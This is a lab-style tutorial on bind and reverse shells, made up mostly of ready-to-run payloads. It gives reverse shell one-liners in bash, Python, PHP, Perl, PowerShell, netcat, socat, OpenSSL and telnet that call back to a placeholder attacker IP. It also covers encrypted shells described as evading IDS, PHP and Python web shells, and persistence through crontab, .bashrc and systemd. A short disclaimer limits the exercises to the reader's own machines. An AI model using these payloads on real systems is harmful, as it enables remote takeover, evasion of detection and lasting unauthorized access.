# Reverse Shell & Bind Shell — Lab

## Overview

Shells are the foundation of remote access. Two types:

- **Bind shell**: Target opens a port. You connect to it.
- **Reverse shell**: Target connects back to you (bypasses NAT/firewalls).

All labs target your **own VPS or local VM**.

---

## 1. Bind Shell — Target Listens, You Connect

### Target opens a shell on port 4444

```bash
# On target (your VM/VPS)
nc -lvnp 4444 -e /bin/bash
```

### You connect from your machine

```bash
# On your laptop
nc TARGET_IP 4444
```

You now have a shell. Try:

```bash
whoami
id
ls -la
uname -a
```

### Python bind shell (more reliable)

```bash
# Target
python3 -c "
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.bind(('0.0.0.0',4444))
s.listen(1)
conn,addr=s.accept()
os.dup2(conn.fileno(),0)
os.dup2(conn.fileno(),1)
os.dup2(conn.fileno(),2)
subprocess.call(['/bin/bash','-i'])
"
```

---

## 2. Reverse Shell — Target Calls Back to You

### You listen for the connection

```bash
# On your laptop
nc -lvnp 4444
```

### Target connects back to you

```bash
# On target
bash -i >& /dev/tcp/YOUR_IP/4444 0>&1
```

### Python reverse shell

```python
# Target runs this
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("YOUR_IP",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/bash","-i"])
```

```bash
# Save as shell.py on target, then run:
python3 shell.py
```

### PHP reverse shell

```bash
# Target runs this PHP one-liner
php -r '$s=fsockopen("YOUR_IP",4444);exec("/bin/bash -i <&3 >&3 2>&3");'
```

### Perl reverse shell

```bash
perl -e 'use Socket;$i="YOUR_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'
```

### PowerShell reverse shell (Windows target)

```powershell
$client = New-Object System.Net.Sockets.TCPClient('YOUR_IP',4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
    $sendback = (iex $data 2>&1 | Out-String );
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

---

## 3. Encrypted Shell (Bypass Detection)

### OpenSSL reverse shell

```bash
# On laptop — listen with SSL
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes
openssl s_server -quiet -key key.pem -cert cert.pem -port 4444

# On target — connect with SSL
openssl s_client -quiet -connect YOUR_IP:4444
```

### Socat encrypted shell

```bash
# Laptop — listen
socat OPENSSL-LISTEN:4444,cert=cert.pem,verify=0,fork STDIO

# Target — connect
socat OPENSSL-CONNECT:YOUR_IP:4444,verify=0 EXEC:/bin/bash
```

---

## 4. Fully Interactive Shell (Upgrade)

Basic reverse shells have no tab completion, no arrow keys, no Ctrl+C.

### Upgrade with Python

```bash
# In the shell you receive:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press: Ctrl+Z to background
# On YOUR terminal:
stty raw -echo; fg
# Press Enter twice
export TERM=xterm
```

### Upgrade with script

```bash
script /dev/null -c bash
# Then Ctrl+D, then:
stty raw -echo; fg
```

### Or use socat (fully interactive from the start)

```bash
# Laptop — listen
socat file:`tty`,raw,echo=0 TCP-LISTEN:4444

# Target — connect
socat exec:'bash -li',pty,stderr,setsid,sigint,sane TCP:YOUR_IP:4444
```

---

## 5. Web Shell (HTTP-based)

If target has a web server, upload a web shell:

### PHP web shell

```bash
# Save as shell.php on target
echo '<?php system($_GET["cmd"]); ?>' > /var/www/html/shell.php

# Access from browser
curl http://TARGET_IP/shell.php?cmd=id
curl http://TARGET_IP/shell.php?cmd=ls%20-la
```

### Python web server as a shell

```bash
# Target
python3 -c "
from http.server import *
import subprocess
class H( BaseHTTPRequestHandler ):
    def do_GET(self):
        r = subprocess.run(self.path[1:], shell=True, capture_output=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write(r.stdout + r.stderr)
HTTPServer(('0.0.0.0', 8080), H).serve_forever()
"

# Your machine
curl http://TARGET_IP:8080/id
curl http://TARGET_IP:8080/uname -a
```

---

## 6. One-Liner Reverse Shell Cheat Sheet

Put YOUR_IP and YOUR_PORT in these:

### Bash
```bash
bash -i >& /dev/tcp/YOUR_IP/YOUR_PORT 0>&1
```

### Python
```bash
python3 -c "import socket,subprocess,os;s=socket.socket();s.connect(('YOUR_IP',YOUR_PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/bash','-i'])"
```

### PHP
```bash
php -r '$s=fsockopen("YOUR_IP",YOUR_PORT);exec("/bin/bash -i <&3 >&3 2>&3");'
```

### Perl
```bash
perl -e 'use Socket;$i="YOUR_IP";$p=YOUR_PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'
```

### Netcat (if -e flag is supported)
```bash
nc -e /bin/bash YOUR_IP YOUR_PORT
```

### Netcat (without -e flag)
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc YOUR_IP YOUR_PORT >/tmp/f
```

### OpenSSL
```bash
openssl s_client -quiet -connect YOUR_IP:YOUR_PORT | /bin/bash | openssl s_client -quiet -connect YOUR_IP:YOUR_PORT
```

### Socat
```bash
socat TCP:YOUR_IP:YOUR_PORT EXEC:/bin/bash
```

### Telnet
```bash
rm -f /tmp/p; mknod /tmp/p p && telnet YOUR_IP YOUR_PORT 0</tmp/p | /bin/bash 1>/tmp/p
```

---

## 7. Full Lab — Reverse Shell from Your VPS

```bash
#!/bin/bash
# Reverse shell lab - get shell from your VPS

LAPTOP_IP=$(ip addr show | grep "inet " | grep -v 127.0.0.1 | awk '{print $2}' | cut -d/ -f1 | head -1)

echo "================================="
echo "Reverse Shell Lab"
echo "Your laptop IP: $LAPTOP_IP"
echo "================================="

echo ""
echo "Step 1: On your VPS, run:"
echo "  nc -lvnp 4444"
echo ""
echo "Step 2: From your laptop, connect back:"
echo "  bash -i >& /dev/tcp/YOUR_VPS_IP/4444 0>&1"
echo ""

# If target is a local VM:
read -p "Target VM IP (or press Enter to skip local VM): " VM_IP

if [ -n "$VM_IP" ]; then
    echo ""
    echo "=== Testing bind shell ==="
    echo "On target VM ($VM_IP), run:"
    echo "  nc -lvnp 4444 -e /bin/bash"
    echo ""
    echo "Connecting from here..."
    echo "id" | nc -w 3 $VM_IP 4444 2>/dev/null && echo "[+] Bind shell works!" || echo "[-] Bind shell failed (target may not be listening)"

    echo ""
    echo "=== Testing reverse shell ==="
    echo "Start listener: nc -lvnp 4444"
    echo "On target VM, run: bash -i >& /dev/tcp/$LAPTOP_IP/4444 0>&1"
fi
```

---

## 8. Persistence — Survive Reboot

### Crontab reverse shell

```bash
# On target
(crontab -l 2>/dev/null; echo "*/5 * * * * bash -i >& /dev/tcp/YOUR_IP/4444 0>&1") | crontab -
```

### .bashrc reverse shell

```bash
# On target
echo "bash -i >& /dev/tcp/YOUR_IP/4444 0>&1 &" >> ~/.bashrc
```

### systemd service

```bash
# On target
sudo tee /etc/systemd/system/shell.service <<EOF
[Unit]
Description=Reverse Shell
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
Restart=always
[Install]
WantedBy=multi-user.target
EOF

sudo systemctl enable shell.service
sudo systemctl start shell.service
```

---

## Tools Summary

| Technique | Use case |
|---|---|
| `nc -e` | Simple bind/reverse shell (if netcat has -e) |
| `bash /dev/tcp` | Reverse shell when only bash is available |
| Python reverse shell | Most reliable cross-platform |
| PHP shell | Web servers |
| Socat | Fully interactive TTY |
| OpenSSL | Encrypted (bypasses IDS) |
| Web shell | Persistence on web servers |
| Cron/systemd | Persistence after reboot |

---

## Security Notes

- **Bind shells** are blocked by firewalls — rarely work on real targets
- **Reverse shells** bypass NAT and most firewalls (outbound connections allowed)
- **Encrypted shells** bypass pattern-based detection
- **Lab only on your own machines** — unauthorized shell access is a crime
- After the lab: check your own firewall rules and see if you're exposed
